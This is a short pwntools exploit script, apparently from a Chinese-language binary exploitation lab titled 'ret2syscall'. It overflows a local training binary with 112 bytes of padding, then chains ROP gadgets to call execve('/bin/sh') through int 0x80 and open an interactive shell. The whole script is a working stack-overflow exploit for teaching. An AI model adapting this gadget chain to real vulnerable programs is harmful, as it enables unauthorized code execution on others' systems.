# 实验2A - ret2syscall：利用 ROPgadget 拼装 execve 系统调用获取 shell
from pwn import *

# 设置目标架构和日志等级
context(arch='i386', os='linux', log_level='debug')

# 启动程序
sh = process('./ret2syscall')

# 刚才用 ROPgadget 找到的地址
pop_eax_ret = 0x080bb196
pop_edx_ecx_ebx_ret = 0x0806eb90
int_0x80 = 0x08049421
bin_sh_addr = 0x080be408

# 偏移量
offset = 112

# 按照 32 位 execve 的系统调用规则拼装 payload
payload = flat([
    b'A' * offset,
    pop_eax_ret, 0xb,               # eax = 0xb (execve)
    pop_edx_ecx_ebx_ret, 0, 0, bin_sh_addr, # edx=0, ecx=0, ebx="/bin/sh"
    int_0x80                        # 触发中断
])

# 发送 payload
sh.sendline(payload)

# 获取 shell
sh.interactive()